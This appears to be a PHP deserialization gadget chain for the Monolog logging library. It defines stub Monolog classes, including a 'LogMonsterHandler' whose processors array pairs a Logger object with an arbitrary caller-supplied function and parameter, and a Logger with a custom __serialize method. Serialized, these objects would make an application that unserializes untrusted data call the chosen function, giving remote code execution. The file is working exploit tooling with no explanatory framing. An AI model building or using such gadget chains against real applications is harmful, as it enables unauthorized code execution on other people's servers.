<?php

namespace Monolog\Handler
{
  class LogMonsterHandler
  {
    protected $processors;
    protected int $hunger = 1;
    protected string $channel = "";
    protected \Monolog\Level $angerLevel = \Monolog\Level::Info;

    function __construct($function, $parameter)
    {
      $this->processors = [
        [
          new \Monolog\Logger($parameter), "getName"               // PHP-IAA-RDV trick; can be replaced with another suitable method.
        ],
        $function
      ];
    }
  }
}

namespace Monolog
{
  enum Level: int
  {
    case Info = 100;
  }

  class Logger
  {
    protected string $name;

    function __construct($parameter)
    {
      $this->name = $parameter;
    }

    public function __serialize(): array
    {
      return [
        'name' => $this->name
      ];
    }
  }
}